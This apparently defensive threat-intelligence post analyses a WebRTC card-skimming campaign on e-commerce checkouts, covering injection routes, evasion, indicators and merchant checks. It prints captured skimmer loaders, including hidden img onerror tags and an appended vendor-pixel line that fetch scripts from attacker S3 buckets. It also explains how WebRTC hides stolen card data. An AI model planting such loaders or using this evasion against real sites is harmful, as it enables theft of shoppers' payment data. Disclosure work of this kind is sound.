---
title: "BrandStatic / TURNcoat: one WebRTC skimming kit, many doors in"
slug: "brandstatic-webrtc-skimmer-campaign"
date: 2026-12-07
description: "We found the WebRTC skimming kit InfoHawk reported before Black Friday independently, in a customer's checkout, and traced it to 39 more sites, 44 in all, with 7 more suspected. How WebRTC hides card theft from security tools, plus indicators, timeline and what to check."
categories: ["threat-intel"]
tags: ["e-skimming", "magecart", "webrtc", "supply-chain", "threat-intel", "indicators"]
author: "PCI Oasis research"
canonicalURL: "https://www.pcioasis.com/blog/posts/threat-intel/brandstatic-webrtc-skimmer-campaign/"
ShowToc: true
TocOpen: true
---
<div class="impact-counter" style="border:2px solid #c0392b;border-radius:8px;padding:1rem 1.25rem;margin:0 0 1.5rem;text-align:center">
<div style="font-size:3rem;font-weight:700;line-height:1;color:#c0392b">44</div>
<div style="font-size:1.1rem;font-weight:600;margin-top:.25rem">sites impacted</div>
<div style="font-size:.9rem;margin-top:.5rem"><strong>5</strong> reported by InfoHawk · <strong>39</strong> more found by PCI Oasis · <strong>7</strong> more suspected from bucket names, server names or target lists</div>
<div style="font-size:.8rem;opacity:.75;margin-top:.35rem">As of 8 December 2026. 118 sites carried the compromised vendor pixel in November and December; the 11 we confirmed are counted above. Sites that loaded a compromised vendor script without being targeted aren't counted.</div>
</div>

<!-- STAGING NOTES (remove before publishing)
- Publish no earlier than 12:00 PM CST / 18:00 UTC, Saturday 12 December 2026 (press embargo): the new loader domains below can be used to find named victims in public scans.
- TODO: update the impact counter and the "Update, 11 December" figures once brandstatic PR #39 (HTTP Archive candidates) is verified. Use only sites confirmed by our own capture or plain-HTTP check.
- No merchant is named beyond the five InfoHawk published. Keep it that way.
- es/fr: update the translations once the English is final.
-->

<div class="update-box" style="border-left:4px solid #c0392b;padding:.75rem 1rem;margin:0 0 1.5rem;background:rgba(192,57,43,.06)">

**Update, 11 December 2026: a larger, quieter family, and a correction.**

- **Most of the campaign doesn't use `/_cf/ice` or `/_cf/rel`.** We've found a relay-only branch of the kit, on [TODO: N] more shops, that builds its WebRTC connection details itself. It makes **no web request at all** before the data channel opens. Some versions connect through TURN relays on domains the operator registered in May and June 2026. Others connect straight to an IP address on UDP port 3479 with no relay. The earliest version we've found dates from April 2026, months before the November attacks.
- **Correction.** We wrote below that an enforced `connect-src` allowlist on payment pages stops the kit before WebRTC opens. That holds only for builds that fetch relay credentials over HTTPS first. It does **not** stop the relay-only builds, and we've struck through that advice. See *What to check* for what does work.
- **The code is in the shop's own files.** In this branch the loader is appended to the shop's own JavaScript (theme bundles, copies of jQuery, plugin libraries) on PrestaShop, WooCommerce and Magento shops. In other cases it comes in through a Google Tag Manager container the operator owns. Checking the files your server actually serves against what you deployed catches it.
- **Two of the eight restaurant brands were re-armed.** The page content we reported on 7 December stayed clean. The loader came back through a second tag-manager container added to each brand's settings, which loads a new loader domain alongside the brand's normal container.
- **A blockchain delivery route.** Some shops read the skimmer from smart contracts on BNB Smart Chain's test network, and earlier from IPFS. That gets [its own post](/blog/posts/threat-intel/etherhiding-webrtc-skimmer/).
- **How we found them.** Scanners that record web requests don't see this family, so we searched the script contents in [HTTP Archive](https://httparchive.org/)'s monthly crawl for the kit's fixed code fragments, then checked every hit against the live site.

</div>

## Summary

We call this campaign **BrandStatic**, after its most consistent fingerprint: the loader is served from Amazon S3 buckets named after a target brand, `<brand>-static`. The mapping isn't one bucket per site. Sites reached through a shared vendor load that route's bucket: all 11 sites behind the compromised pixel loaded `lascanas-static`. We call the kit itself **TURNcoat**, after the TURN relay servers it hides its traffic behind; it has since moved off S3, so we refer to the whole as **BrandStatic / TURNcoat**.

On 27 November 2026 InfoHawk reported a card skimmer that ran on five retail checkouts the week before Black Friday: Lascana, Samsonite, American Tourister, Revolve and FWRD. It sends stolen data over a WebRTC data channel rather than an ordinary web request. The affected sites removed it on 24 and 25 November.

**We found this kit independently.** Our own crawler recorded the loader on a customer's checkout page on 11 November 2026, more than two weeks before InfoHawk published, and our investigation started from that customer's case, not from InfoHawk's indicators. Working from it, we found the same kit on more sites, through more ways in, over a longer period:

- **39 more sites.** 11 were reached through one compromised marketing pixel. 8 restaurant brands had it in the page content stored in their ordering portal. A subscription service had it in its own pages on all 8 country sites, and a supplement brand had it in its page head. Two more S3 buckets used a different file name, and we couldn't tell which sites loaded them. Since 7 December we've found 11 more: through merchants' own script files, donation-form and payment-page settings, a referral pixel, a chat-widget vendor's hosted script, and a ticketing site's homepage that was still serving the loader on 8 December.
- **About 36 to 60 hours of vendor compromise.** The Quorum pixel was altered between 22 and 24 November. Every site carrying the pixel in that window loaded the loader, not just Lascana.
- **The loader hides in content, not code.** On at least two sites it was a hidden `<img onerror>` tag stored in a text field: a card-number label, and the page content stored in a restaurant ordering portal. Any page that renders that field runs it. A code review or a file-integrity check of the site's own JavaScript finds nothing.
- **The infrastructure is still up.** As of 7 December the command server's wildcard DNS still resolves to 134.122.208.181 (already on Report URI's indicator list) and 134.122.208.174 (not previously published).

## What was already public

InfoHawk's report (republished by several outlets) described:

- the loader file names `gtage.js` and `Insds.js`, served from Amazon S3 buckets named `<brand>-static`;
- the relay host `northbridgeads.com`, with routes `/_cf/ice` and `/_cf/rel`;
- the WebRTC data channel through Cloudflare's TURN relay;
- targeting of mobile-sized checkout pages;
- three injection routes: an altered Quorum pixel (Lascana), an edited Seers cookie-consent setting (Samsonite and American Tourister), and a file on Revolve's own CDN (Revolve and FWRD).

Everything below is new, or confirms that reporting with primary evidence.

## Why WebRTC: the evasion technique

WebRTC (Web Real-Time Communication) is the browser technology behind video calls, screen sharing and in-browser chat. Besides audio and video it offers **data channels**: a direct, encrypted pipe between the browser and another endpoint that can carry any data. Every modern browser has it built in, and many legitimate sites use it.

BrandStatic / TURNcoat uses a data channel instead of an ordinary web request, and that is what makes it hard to see:

- **It isn't a web request.** Most skimmer detection watches HTTP traffic: requests in the browser's network log, proxy and WAF logs, script and request inventories. Card data sent over a data channel never shows up as an HTTP request to anyone's server.
- **It's encrypted end to end** (DTLS), and it usually runs over UDP. Network tools that inspect HTTPS still can't read it.
- **It goes through relays on trusted infrastructure.** The kit forces traffic through TURN relay servers, including Cloudflare's, so the destination looks like a large, legitimate provider.
- **There is no prompt.** Browsers ask before a site uses the camera, microphone or screen, but not before it opens a data channel. The shopper sees nothing.
- **Content Security Policy doesn't reliably cover it.** `connect-src` governs fetch and XHR, not the WebRTC connection itself, and browser support for a separate WebRTC policy is limited.
- **The stealing code arrives the same way.** The loader on the page contains no skimming code. The operator pushes it down the data channel and the loader runs it with `eval`, so it never exists as a file to scan or hash.

The weak point is setup, *for the builds that fetch their relay details*. (**Correction, 11 December:** the relay-only builds skip this step entirely; see the update at the top.) Before the data channel opens, these builds make two ordinary HTTPS requests to fetch relay credentials and exchange connection details (`/_cf/ice` and `/_cf/rel`). Those requests are visible to browser monitoring. They also show up in CSP violation reports, but only if your policy blocks them and has reporting configured, so an absence of reports doesn't rule them out. ~~An enforced `connect-src` allowlist on payment pages that doesn't include the attacker's host blocks them, so WebRTC never starts.~~ That blocks these builds' setup requests, but not the relay-only builds.

**Update, 8 December 2026: we have the stealing code.** We captured the code the operator pushes down the data channel to a live site's visitors. It waits for the shopper to press the payment form's continue button, then reads the cardholder name, card number, expiry date, CVV, phone, email and billing address. It skips masked or invalid card numbers, encrypts what it collected with the operator's public key, and sends it back over the same data channel. No web request ever carries the card data.

## How we found it

A customer's checkout page, served by their own ASP.NET application, carried this tag inside the "Card Number" label, in all eight of their language sites:

```html
<img src=x style='display:none' onerror="(function(){try{if(window.__m){return}window.__m=1;
  var s=document.createElement('script');s.src='https://<brand>-static.s3.amazonaws.com/gtage.js';
  s.async=true;document.body.appendChild(s)}catch(e){}})()">
```

The pattern is a broken, hidden image whose error handler injects a script, guarded to run once, with a file name that imitates Google's `gtag.js`. By the time we looked, AWS had disabled the bucket (`AllAccessDisabled`). We then searched public urlscan.io scans for the file name, the bucket pattern, the command-server domain and its IP addresses, and the payload hashes.

## Ways in

| Route | Sites | Dates seen | Loader |
|---|---|---|---|
| Altered vendor pixel (`qscripts.s3.amazonaws.com/pscript.js`, Quorum) | 11: home goods, mattress and bedding brands, a utility, an RV dealer, flooring, dental, cleaning and small shops | 23–24 Nov | `lascanas-static/gtage.js` |
| Stored page content in a restaurant ordering portal | 8 restaurant brands | 30 Nov – 7 Dec | `<brand>-static/gtage.js`, via `<img onerror>` + `localStorage` + `eval` |
| Text in the merchant's own server-rendered page (card-number label, ASP.NET) | 1 subscription service (8 country sites) | 11 Nov – 6 Dec in our scans | `<brand>-static/gtage.js`, via `<img onerror>` |
| Script tag in the page head (Magento 2 admin "HTML head" area, by its position) | 1 supplement brand | 22 Nov | `<brand>-static/gtage.js` (served empty: not enrolled) |
| A first-party marketing script on the merchant's CDN (already reported) | Revolve / FWRD | 21 Nov | `fwrd-static/gtage.js` |

**Since 7 December** the routes have widened: code appended to merchants' own script files (a travel agency, a clinic's bill-pay site, a donation platform), loader tags in donation-form and government payment-page settings, two vendor scripts modified on the vendor's own storage (a referral pixel and a chat widget, which targeted three retail checkouts), and a script tag in a large ticketing site's homepage template.

In two more buckets an earlier file name, `infoca.js`, was scanned on 20 and 21 November. Both were already blocked, and no scan shows which pages loaded them. Their names, like two of the command-server subdomains, suggest further targets, but that rests on the names alone.

### The vendor window

urlscan keeps the bytes of every script it records, so we could date the pixel's versions:

| Version | Size | SHA-256 (prefix) | Seen |
|---|---|---|---|
| Clean | 3,808 B | `e524521ead7a` | until 22 Nov 11:17 UTC |
| **Modified** (one line appended) | 4,010 B | `ac234b0b1b6c` | **23 Nov 04:47 – 24 Nov 16:51 UTC** |
| Clean | 3,809 B | `5a65040df44d` | from 24 Nov 23:01 UTC |

The appended line:

```js
;(function(){try{var s=document.createElement("script");
  s.src="https://lascanas-static.s3.amazonaws.com/gtage.js";s.async=true;
  (document.head||document.documentElement).appendChild(s);}catch(e){}})();
```

In November and December, urlscan saw 118 sites carrying this pixel. Any of them that served pages during the window loaded the loader, whether or not it ever ran their checkout. If you run the Quorum pixel, check your own logs and session recordings for 22–24 November.

### Content, not code

Two of the direct injections are the same trick in different places. On the restaurant chain's site, the restaurant ordering portal returned this as stored page content:

```json
"content": "<img src=x style='display:none' onerror=\"localStorage.x='var s=document.createElement(\\'script\\');s.src=\\'https://<brand>-static.s3.amazonaws.com/gtage.js\\';document.head.appendChild(s);window.__qa_<brand>=1;';eval(localStorage.x)\">"
```

The single-page app rendered that field as HTML. On the subscription service, the same tag sat in the translated text of a form label. Neither site's JavaScript files changed. Whoever did this could write to a content or configuration field. From outside we can't tell how. An admin or integration account, an API key, a vendor's back office, or an application bug such as broken access control or injection in whatever stores that field would all leave the same trace. The victims run different stacks (IIS/ASP.NET, a React app on S3 and CloudFront, Magento behind Cloudflare, nginx), so one server vulnerability shared by all of them is unlikely. Compromised accounts are a plausible common thread, but initial access is unconfirmed until the site owners' audit logs show which account or process wrote the field.

## The payload

We recovered two builds of the payload, about 41 KB each. They are per-victim builds of one kit that calls itself `quickfetch` and exposes the global `KghRtc`.

- **Staged and encrypted.** The loader contains no skimming code. Its first request goes to `<label>.northbridgeads.com` (`/_cf/ice`, under the `/api/v1/connect` base) and returns a "catalog" encrypted with AES-GCM under a PBKDF2-derived key and checked against a digest pinned in the build. The catalog holds relay (TURN) credentials and a session token, not code. The skimming code itself is the second stage: the operator sends it over the data channel once it opens, and the loader runs it with `eval` (see *Why WebRTC* above). An HTTP capture recovers the loader and the encrypted setup traffic, but never the skimming code.
- **Per-victim targeting.** Each build carries a host list and page paths. One retail build runs only on `/fw/PaymentOptions.jsp` and its mobile twin, and only on narrow or touch screens. The restaurant build runs on every device. Sites that aren't enrolled get `{available:false}`, which is what one victim's empty `gtage.js` looked like.
- **Exfiltration over WebRTC.** `/_cf/ice` returns relay (TURN) credentials and `/_cf/rel` exchanges the offer. Data then leaves over a data channel. CSP `connect-src` does govern the two bootstrap requests, so a strict allowlist on payment pages stops *these* builds before WebRTC opens. The relay-only builds make no bootstrap request (see the 11 December update), and nothing in CSP reliably governs the data channel itself.

## Infrastructure

- `northbridgeads.com`: DNS at dnsowl.com (NameSilo). `*.northbridgeads.com` is a wildcard CNAME to `qj9whquw.mkgji2sf.kunlun999.cc`.
- That host resolves to **134.122.208.181** and **134.122.208.174**, still live on 7 December.
- Command-server subdomains seen in public scans: `fwrd` and three more, each named after its target.
- S3 buckets: `lascanas-static` and `fwrd-static` (both already public), plus about a dozen more per-victim buckets, named in the indicator feed we've shared with the affected parties. As of 7 December AWS has disabled most of them.

## Indicators

```
Domains   northbridgeads.com, *.northbridgeads.com, kunlun999.cc
IPs       134.122.208.181, 134.122.208.174
URLs      https://<brand>-static.s3.amazonaws.com/gtage.js
          https://<brand>-static.s3.amazonaws.com/infoca.js
          https://<brand>-static.s3.amazonaws.com/Insds.js   (per InfoHawk)
Paths     /api/v1/connect, /_cf/ice, /_cf/rel
Strings   KghRtc, quickfetch, window.__m, window.__qa_*, localStorage.x
          <img src=x style='display:none' onerror=
Added 11 December 2026 (relay-only branch):
Loaders   r1l.me/js/g.js, www.yovqem.com/js/bundle.min.js, www.zjxqav.com/js/gtage.js,
          www.qirxul.com, www.dovuwu.com/inc/gtage.js, www.jehowo.com/api/frontend/*.js,
          qjvuxi.com, vzqxim.com
TURN      cdn.infolservice.com:443, relay.datagoogle-cache.com:443, relay.backupper.pro:443,
          api.securesflare.com:443, api.cloudservicecon.com:443 (on registrar hold),
          libgyjka.top, hgnklghtu.top, liveghotbfg.top
Direct    UDP 3479 to 31.77.57.74, 95.164.123.166, 208.123.119.119, 103.141.13.26
GTM       GTM-PPPBF3TJ, GTM-MS5MKSVL (operator-owned containers)
Strings   'RTC'+'Peer'+'Connec'+'tion'   'tu'+'rn:'   iceTransportPolicy:'relay'
          'gz:'+location.href   __EOF__   'ice-'+'ufrag'   'webrtc-'+'data'
          A256GCM-PBKDF2-SHA256   rtc-signal-v1
SHA-256   ac234b0b1b6ceb6da6270b228685af4ec16a98d118a972b15402ca9e6fb99213  (modified pscript.js)
          b98c316780a5d813f89650ec469f457e7dbdb49d796e892c0f150df0eb380c1f  (payload build, restaurant)
          54611e8f821d2e8ef169ac360ae124e238b4025777eb7308e8bc48ddfa933702  (payload build, retail)
```

## What to check

1. **Search your rendered HTML, not only your source code.** Search the HTML for `onerror=` and `-static.s3.amazonaws.com`, including text that comes from a CMS, translation files, a tag manager, consent-banner settings, and your vendors' configuration APIs.
2. **Check your vendors' change windows.** If you run the Quorum pixel, treat 22–24 November as an exposure window and review it with your payment provider.
3. **Allowlist `connect-src` on payment pages, but don't rely on it alone.** It blocks the bootstrap of the builds that fetch relay details, and it blocks the [blockchain-delivered](/blog/posts/threat-intel/etherhiding-webrtc-skimmer/) stub, but not the relay-only builds (updated 11 December). Add `script-src` without `'unsafe-inline'` to stop inline `onerror` handlers.
4. **Compare the files you serve with the files you deployed.** The relay-only branch is appended to the shop's own JavaScript. Check what your server and CDN actually deliver, not just your repository.
5. **Watch for WebRTC on payment pages.** A `RTCPeerConnection` created with `iceTransportPolicy: 'relay'`, or one that gets an answer with no signalling request, shouldn't happen at checkout. Runtime monitoring in the browser sees this. Network logs don't.
6. **Audit your tag manager.** Look for containers you don't own in your platform or brand settings, and custom-HTML tags you didn't write.
7. **Find out who wrote the field, then rotate.** Check the audit log or history of the content store for the account or process that last changed the affected text. Rotate credentials and turn on MFA for every account that can edit page content, labels or tag configuration, not only code-deploy credentials. If no account explains the change, look for an application flaw in the component that stores that content.
8. **Test the way the attacker targets.** Use a phone-sized, touch-enabled browser on the actual payment step. Desktop scans of the home page miss this kit.

## Credit and disclosure

We found BrandStatic / TURNcoat independently, through our own monitoring of a customer's checkout; our earliest recording of the loader is from 11 November 2026. InfoHawk was first to report the campaign publicly, on 27 November 2026, naming the first five victims, the relay host and the WebRTC technique, and we credit them for that. On 7 December 2026 we notified all remaining parties we discovered and shared the indicators with them.
